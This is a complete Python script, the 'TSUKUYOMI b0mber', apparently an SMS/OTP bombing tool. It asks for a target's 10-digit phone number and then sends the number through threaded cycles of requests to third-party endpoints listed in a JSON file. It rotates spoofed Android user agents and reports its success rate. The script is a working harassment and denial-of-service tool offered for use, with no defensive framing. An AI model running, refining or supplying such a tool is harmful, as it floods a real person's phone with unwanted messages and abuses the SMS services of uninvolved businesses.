#!/usr/bin/env python3
import json
import random
import threading
import time
import sys
import os

import requests
from colorama import Fore, Style, init

init(autoreset=True)

BANNER = f"""{Fore.RED}
  ████████╗███████╗██╗   ██╗██╗  ██╗██╗   ██╗
  ╚══██╔══╝██╔════╝██║   ██║██║ ██╔╝╚██╗ ██╔╝
     ██║   ███████╗██║   ██║█████╔╝  ╚████╔╝
     ██║   ╚════██║██║   ██║██╔═██╗   ╚██╔╝
     ██║   ███████║╚██████╔╝██║  ██╗   ██║
     ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝
{Fore.CYAN}      T S U K U Y O M I   b 0 m b e r
{Fore.YELLOW}      by kstrawboy-dev{Style.RESET_ALL}
"""

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 7) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 14; ONEPLUS KB2001) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 10) AppleWebKit/537.36",
]

STATS = {"sent": 0, "failed": 0}
LOCK = threading.Lock()


def load_endpoints(path="endpoints.json"):
    if not os.path.exists(path):
        print(f"{Fore.RED}[!] endpoints.json not found{Style.RESET_ALL}")
        sys.exit(1)
    with open(path) as f:
        return json.load(f)


def build_payload(obj, number):
    def sub(value):
        if isinstance(value, str):
            return value.replace("{number}", number)
        if isinstance(value, dict):
            return {k: sub(v) for k, v in value.items()}
        if isinstance(value, list):
            return [sub(v) for v in value]
        return value
    return sub(obj)


def fire(api, number):
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Content-Type": "application/json",
        "Accept": "application/json",
    }
    payload = build_payload(api.get("json", {}), number)
    url = api["url"].replace("{number}", number)
    try:
        if api["method"].upper() == "POST":
            r = requests.post(url, json=payload, headers=headers, timeout=8)
        else:
            r = requests.get(url, params=payload, headers=headers, timeout=8)

        ok = r.status_code in (200, 201, 202, 204)
        with LOCK:
            if ok:
                STATS["sent"] += 1
                print(f"{Fore.GREEN}[+] {api['name']:<14} -> {r.status_code}{Style.RESET_ALL}")
            else:
                STATS["failed"] += 1
                print(f"{Fore.YELLOW}[~] {api['name']:<14} -> {r.status_code}{Style.RESET_ALL}")
    except requests.RequestException:
        with LOCK:
            STATS["failed"] += 1
            print(f"{Fore.RED}[-] {api['name']:<14} -> dead{Style.RESET_ALL}")


def main():
    print(BANNER)
    number = input(f"{Fore.CYAN}[?] target number (10 digit, no +91): {Style.RESET_ALL}").strip()
    if not (number.isdigit() and len(number) == 10):
        print(f"{Fore.RED}[!] invalid number — needs exactly 10 digits{Style.RESET_ALL}")
        sys.exit(1)

    try:
        rounds = int(input(f"{Fore.CYAN}[?] cycles (each cycle hits every api): {Style.RESET_ALL}").strip() or "10")
    except ValueError:
        rounds = 10

    try:
        delay = float(input(f"{Fore.CYAN}[?] delay between cycles in sec (0.5 recommended): {Style.RESET_ALL}").strip() or "0.5")
    except ValueError:
        delay = 0.5

    endpoints = load_endpoints()
    total = rounds * len(endpoints)
    print(f"\n{Fore.MAGENTA}[*] {len(endpoints)} endpoints loaded, {rounds} cycles, ~{total} total requests{Style.RESET_ALL}")
    print(f"{Fore.MAGENTA}[*] engaging target {number}...\n{Style.RESET_ALL}")

    start = time.time()
    for cycle in range(1, rounds + 1):
        threads = [threading.Thread(target=fire, args=(api, number)) for api in endpoints]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        print(f"{Fore.CYAN}--- cycle {cycle}/{rounds} | sent: {STATS['sent']} failed: {STATS['failed']} ---{Style.RESET_ALL}")
        if cycle < rounds:
            time.sleep(delay)

    elapsed = round(time.time() - start, 1)
    rate = round(STATS["sent"] / (STATS["sent"] + STATS["failed"]) * 100, 1) if (STATS["sent"] + STATS["failed"]) else 0
    print(f"\n{Fore.GREEN}[✓] done in {elapsed}s — success rate {rate}%{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[i] low rate? refresh dead endpoints in endpoints.json{Style.RESET_ALL}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] aborted by user{Style.RESET_ALL}")
